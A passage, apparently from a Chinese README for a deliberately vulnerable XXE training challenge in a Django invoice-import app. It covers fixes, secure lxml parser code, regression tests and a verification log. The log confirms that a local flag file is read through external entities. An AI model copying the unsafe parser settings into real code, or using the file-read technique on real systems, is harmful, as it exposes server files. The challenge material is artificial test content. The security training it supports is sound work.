- 利用后健康检查、首页无残留、正常解析恢复：3 项。

脚本支持不传 `--expected-flag`：此时从 XXE 回显字段中提取 Flag 并调用 `/verify` 验证；建议调度验收时显式传入注入值，以同时校验定位准确性。

---

## 八、修复对照

| 漏洞根因 | 修复措施 | 本场景修复示例 |
|---|---|---|
| 对不可信 XML 开启 `resolve_entities=True` 与 `load_dtd=True`，未禁止 DTD/实体 | **显式禁用实体与 DTD 解析**，拒绝 `DOCTYPE`/`ENTITY`，并对报文做严格模式校验；不依赖库的默认行为 | 使用 `XMLParser(resolve_entities=False, load_dtd=False, no_network=True, dtd_validation=False, huge_tree=False)`；解析前拒绝含 DTD 声明的输入；只接受固定根节点与字段白名单 |
| 将不可信 XML 的解析结果直接映射到页面展示字段 | **输入校验 + 最小化解析**：不接受任意结构；只读取业务字段，类型/长度/格式校验；不调用 `xinclude()` | 发票字段采用固定 XPath 与值类型校验（金额转为 `Decimal`、长度上限），未知元素忽略/拒绝；模板继续自动转义 |
| 默认解析器行为随版本可能变化，且安全默认不等于全局关闭实体 | **测试驱动 + 纵深防御**：安全配置显式化，单元测试覆盖外部实体/DTD/参数实体/XInclude/畸形输入 | 修复后回归测试应断言带 `DOCTYPE` 的外部实体请求被 4xx 拒绝且响应不含 `/app/flag` 内容 |
| Flag 与 XML 解析在同一应用进程权限内，解析器一旦成功即可读取 | **信任域隔离**：将 Flag 与通关校验移出持有 XML 解析能力的进程/容器；解析服务不挂载 Flag，且以更低权限运行 | 独立 `verify` 服务或平台侧持有 Flag；应用只把用户提交值转发给校验服务；解析进程以 `nobody`/独立沙箱运行且无 Flag 访问权限 |
| 单容器、非 root 只降低系统面风险，不阻止读同用户文件 | **最小权限 + 只读根文件系统 + 无敏感挂载**：解析服务使用独立低权限用户、只读根、`no-new-privileges`，不共享宿主目录 | 本场景已采用非 root 10001、`/app/flag` 0400、清除进程环境 `FLAG`；根治仍需移除“可解析任意本地实体”的能力或做文件系统隔离 |
| 缺少输入边界可能造成解析资源消耗 | 限制包体大小、关闭 `huge_tree`、设置解析与请求超时；按业务限制明细数量 | 当前已有 256 KB 上限、`huge_tree=False`、Gunicorn 超时与 50 条展示上限；修复版应进一步限制实体展开/DTD 声明并在网关层限流 |

### 8.1 安全解析示例（文档对照，不应用到当前漏洞版）

```python
from lxml import etree
from billing.xml_import import InvoiceImportError, MAX_XML_BYTES

SECURE_PARSER = etree.XMLParser(
    resolve_entities=False,   # 不展开任何实体
    load_dtd=False,           # 不加载 DTD
    no_network=True,          # 禁止网络获取
    dtd_validation=False,
    huge_tree=False,
)


def parse_invoice_safe(raw: bytes):
    if not raw or len(raw) > MAX_XML_BYTES:
        raise InvoiceImportError("发票报文为空或超过大小限制")
    # 直接拒绝 DTD/实体声明；结合安全解析器形成纵深防御。
    upper = raw.upper()
    if b"<!DOCTYPE" in upper or b"<!ENTITY" in upper:
        raise InvoiceImportError("发票报文不支持 DTD 或实体声明")

    root = etree.fromstring(raw, parser=SECURE_PARSER)
    if root.tag != "invoice":
        raise InvoiceImportError("根节点应为 <invoice>")

    # 继续使用固定字段读取与类型/长度校验；不要调用 root.xinclude()；
    # 拒绝未知顶层元素，金额限定为十进制数字，文本限长。
    # 也可以直接改用 JSON 发票格式，以彻底避开 XML 解析器攻击面。
```

> 仅设置 `resolve_entities=False` 并不足够：仍应拒绝 DTD/实体声明、显式关闭 XInclude、使用固定模式校验，并在升级 libxml2/lxml 后重新验证。用 JSON 替代 XML、或使用经验证的安全解析库（如 `defusedxml` 的相应接口）也是更彻底的方向；不要将默认配置的“目前不报错”当作安全保证。

### 8.2 Flag 与校验服务隔离

最彻底的结构性修复是拆分信任域：XML 解析服务不再持有 `/app/flag`；通关校验由独立服务或平台侧完成，只保存 Flag 或其哈希，并仅比较用户提交值。解析容器即使仍被 XXE 读取，也读不到业务机密。若保留单容器教学形态，则至少禁用外部实体/DTD、拒绝危险声明、限制报文字段，并接受“解析进程与 Flag 同域”的残余风险。

### 8.3 修复后的回归验证建议

- 提交 `exploit/xxe-payload.xml`：返回 `400`（或统一 4xx 安全错误），页面/响应中不出现 `/app/flag` 内容，也不泄露解析器异常堆栈。
- 提交外部 DTD、参数实体、XInclude、`file://`/`http://` 实体：均被拒绝，且无网络/本地文件读取。
- 提交正常示例 XML 与自定义 XML：字段、金额、明细正常显示；金额非法字符仍被安全处理。
- 提交畸形 XML、错误根节点、空输入、超限输入：返回友好 4xx，不出现 500 或 traceback。
- 首页、`/healthz`、静态资源、`/flag`、`/app/flag`、`/static/flag`、日志均不含 Flag；`/verify` 正反例行为保持不变。
- 若拆分校验服务，确认解析容器内不存在 Flag 文件或环境变量，且无法访问校验服务的私密存储。

当前漏洞版冒烟脚本断言的是“漏洞可利用”；修复后应改为断言“外部实体被阻断、Flag 不可得”，并在修复变更上重新运行全量测试。

---

## 九、验证记录

测试环境：Windows 11 宿主机 · Docker 29.10.2（Docker Desktop，Linux 容器）· Docker Compose v5.8.1 · Windows PowerShell 5.1 / pwsh · 宿主 Python 3.14.7（仅运行标准库测试脚本）· 容器内 Python **3.12.16**、Django **5.2.20 LTS**、lxml **6.2.1**（libxml2 **2.14.6**）、Gunicorn **27.0.1**、WhiteNoise **6.12.0** · Microsoft Edge **159.0.4402.78**（无头浏览器与 DevTools 自动提交）· Node v24.21.0（仅用于浏览器自动化，不是应用运行依赖）。完整记录见 [`verification-report.md`](docs/evidence/verification-report.md)。

| 验证项 | 实际结果 |
|---|---|
| Compose 配置 | ✅ `docker compose -p cns-xxe config -q` 退出码 0；默认映射 `8000:8000`，设置 `HOST_PORT=18010` 时映射 `18010:8000`；`FLAG` 自定义值可正确传入 |
| 镜像构建 | ✅ 无缓存重建 `BUILD_EXIT=0`；`cns-range/xxe-python-django:latest`，约 **261MB**，镜像 ID `05eeb9666b98`；6 个依赖锁定安装成功；`collectstatic` 收集 2 个静态文件；见 [`build-output.txt`](docs/evidence/build-output.txt) |
| 启动与健康检查 | ✅ 项目 `cns-xxe`，容器 `cns-xxe-app-1`，`0.0.0.0:18010->8000/tcp`；healthy；`GET /healthz` → `200 {"status":"UP","app":"InvoiceFlow"}` |
| 运行用户与资源 | ✅ Gunicorn master 与 2 个 worker 均 uid/gid `10001(invoiceflow)`；`mem=536870912`（512MiB）、`nanoCpus=1000000000`、`pidsLimit=256`、`securityOpt=["no-new-privileges:true"]`、`restart=no` |
| 内存实测 | ✅ 运行态归档（完整冒烟与双实例测试后）cgroup v2 `memory.peak=120,328,192` 字节 ≈ **114.8 MiB**；`memory.current=94,167,040` 字节 ≈ 89.8 MiB；`low/high/max/oom/oom_kill/oom_group_kill` 均为 0 |
| lxml / libxml2 | ✅ `lxml 6.2.1`，libxml2 `(2, 14, 6)`；默认解析器报 `Entity 'xxe' not defined`，显式配置得到 32 字符 Flag，安全配置得到空值；见 [`runtime-checks.txt`](docs/evidence/runtime-checks.txt) |
| Flag 存放 | ✅ `/app/flag` 权限 `400`、属主 `invoiceflow:invoiceflow`、32 字节；`/app` 为 root 755；`/app/private` 为 `invoiceflow` 700 且回退文件数 0；`/app/flag.txt` 不存在；`/proc/1/environ` 无 `FLAG=` |
| 日志 Flag 扫描 | ✅ 全量 Gunicorn 日志中 `flag{...}` 匹配数 `0`；仅见请求行、状态码、入口提示与健康探测 |
| 首页与文案 | ✅ 200，9,381 字节；标题「电子发票导入 · 票流」；仅业务内容；不含题目/挑战/靶场/hint/flag/CWE/OWASP/漏洞/分值/verify/XXE/外部实体；初始 HTML 无 Flag |
| 静态资源与浏览器 | ✅ `/static/billing/style.css` 200 `text/css` 22,959 字节；`favicon.svg` 200 `image/svg+xml`；Edge 真实点击后样式表 1 个、`.topbar` 计算 display=flex、主按钮渐变/卡片阴影生效；见 [`browser-checks.txt`](docs/evidence/browser-checks.txt) 与两张截图 |
| 正常功能 | ✅ 示例文本提交 200；发票抬头/号码/日期/购方/销方/2 条明细/不含税/税额/价税合计共 17 个期望值全部显示；上传 `stars-invoice.xml` 正确渲染 `FP-2026-0099`、星河书店、数据备份服务，且旧编辑框买方的文本不出现（文件优先）；转义与无 SSTI 断言通过 |
| 异常输入 | ✅ 畸形 XML → 400 友好提示；错误根节点 → 400；空输入 → 400；262,179 字节超限输入 → 413「超过 256 KB 限制」；均无 traceback / `lxml` / 异常值 / Flag |
| CSRF | ✅ 不带 Token 的导入 POST → 403；带 Token + Cookie 的正常与 XXE 请求均成功 |
| XXE 漏洞链 | ✅ 上传及编辑框两条路径均将 `file:///app/flag` 展开到 `invoice-title` 与 `buyer-name`；页面回显 `flag{dev_xxe_python_django_2026}`；`/verify` 返回 `{"passed": true}` |
| Flag 不可直接取得 | ✅ `/flag`、`/app/flag`、`/static/flag` 全为 404 且响应无 Flag；`/healthz`、初始/干净首页、错误页与日志均无 Flag |
| `/verify` | ✅ 错误/缺失/空/非字符串/null/畸形 JSON 均为 `200 {"passed": false}`；利用取得的 Flag 为 `{"passed": true}`；GET 为 `405 {"passed": false}` |
| 自动冒烟测试 | ✅ **40/40 通过，退出码 0**；[`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)（最终镜像、重启后归档） |
| 自定义 Flag 双实例隔离 | ✅ 实例 B（`cns-xxe-flagcheck`，18020，`FLAG=flag{custom_xxe_instance_b_7e4c1a}`）冒烟 **40/40**；B 接受自定义值、拒绝默认值；A 拒绝自定义值、接受默认值；B 重启后仍保持自定义值；B 已 `down` 清理；见 [`smoke-test-output-custom-flag.txt`](docs/evidence/smoke-test-output-custom-flag.txt) |
| 重启 | ✅ `docker compose -p cns-xxe restart` 后 healthy；最终冒烟 40/40；A 与 B 的重启行为均已验证 |
| 浏览器截图 | ✅ Edge 无头真实渲染与表单提交：[`01-invoice-import-home.png`](docs/evidence/01-invoice-import-home.png)（1440×1040）、[`02-invoice-preview.png`](docs/evidence/02-invoice-preview.png)（1440×1764，正常示例预览，无 Flag） |
| 清理与最终状态 | ✅ 临时文件、探测脚本、`.edge-cdp`、`__pycache__` 已清理；实例 B 已移除；主实例 A 保持在 `cns-xxe`、端口 18010、healthy；未停止/修改其他场景容器 |

构建与运行原始日志：[`build-output.txt`](docs/evidence/build-output.txt)、[`runtime-checks.txt`](docs/evidence/runtime-checks.txt)、[`browser-checks.txt`](docs/evidence/browser-checks.txt)。完整分析见 [`verification-report.md`](docs/evidence/verification-report.md)。

---

## 十、边界说明与注意事项

1. **仅限教学**：XXE 可读取应用进程可读的任意本地文件（包括 `/app/flag`）；容器内还包含 Flag。请只在本地隔离环境或调度器分配的内网实例中使用，禁止暴露到公网、校园网公共网段或生产环境。
2. **Flag 生命周期**：默认开发值为 `flag{dev_xxe_python_django_2026}`（与 `flag.txt` 一致）；生产/调度必须通过 `FLAG` 注入每实例唯一值。入口脚本优先使用 `FLAG`，其次复用已有 `/app/flag`，最后使用镜像内 `/app/private/flag.txt` 开发回退并立即删除。直接读取 `/app/flag` 的期望值仅在应用进程内使用，不通过任何响应回显，除 XXE 回显外。
3. **环境变量的可见性边界**：入口脚本在启动 Gunicorn 前 `unset FLAG`，运行进程（含 worker）环境中没有 `FLAG`；但 compose 配置中的 `FLAG` 仍由调度器/Docker daemon 管理，有 Docker 管理权限的人可见。这符合 `meta.flagType=env` 的注入方式，不等同于对宿主机管理员的隔离。
4. **没有数据库/会话/登录**：应用不设账号体系，不保存上传内容和历史；页面表单有 CSRF 防护，但所有能访问页面的人都能发起 XXE。并发使用请由调度器按用户分配独立实例与唯一 `FLAG`。
5. **CSRF 说明**：`POST /invoices/import/` 默认开启 CSRF 校验，需通过页面或先获取 Token；`POST /verify` 为无状态平台 API，使用 `@csrf_exempt`。这是便于平台调用的简化设计，不属于本场景要教学的漏洞；生产化应使用同源 API + 认证机制，不要简单依赖 CSRF Cookie。
6. **本地文件读取与网络**：`no_network=True` 禁止网络加载（降低 SSRF 和外部依赖风险），但 `file://` 仍可用，因此 XXE 可读本地文件。修复必须禁止实体与 DTD，而不是只加网络限制。
7. **资源限制不是完整防 DoS**：256 KB 输入上限、`huge_tree=False`、50 条展示上限、Gunicorn 超时与容器 512MiB/1 CPU/256 pids 限制了误用规模，但恶意本地文件读取/实体扩展仍可能消耗资源；调度器应按超时回收。
8. **Flag 格式**：Flag 按单行 UTF-8 纯文本处理。若注入值包含 XML 控制字符/特殊实体字符，XXE 回显可能被解析器或模板自动转义影响；`/verify` 仍按原值（首尾空白除外）比较。默认与已测自定义值均为普通 `flag{...}` 文本。
9. **构建环境**：首次构建需要能拉取 `python:3.12-slim` 和 PyPI 锁定 wheel；正常运行和漏洞验证不依赖外网。离线部署需预先缓存基础镜像与 wheel/私有源。
10. **镜像与端口**：容器端口固定 8000；宿主端口由 `HOST_PORT` 控制（默认 8000）。本次交付实际验证使用 18010、compose 项目 `cns-xxe`、容器 `cns-xxe-app-1`、镜像 `cns-range/xxe-python-django:latest`（ID `05eeb9666b98`，261MB）；其他端口/项目名请按调度器约定替换。
11. **目录与元数据**：场景目录 `challenges/xxe-python-django/` 与 `meta.json.id` 一致；`meta.json` 未改动，`hint` 保持为“接口会解析上传的 XML，尝试通过外部实体读取服务器上的文件。”，与实现相符。`exploit/xxe-payload.xml` 仅用于手工复现，已被 `.dockerignore` 排除，不进入运行镜像。
12. **证据与截图**：截图由 Edge 无头浏览器真实加载页面产生；第二张截图通过 DevTools 自动点击「解析并预览」后生成，仅展示正常示例发票，不含 Flag。自动化测试与报告中的数值以最终镜像实跑为准；镜像 ID/内存等会随重新构建运行而变化。
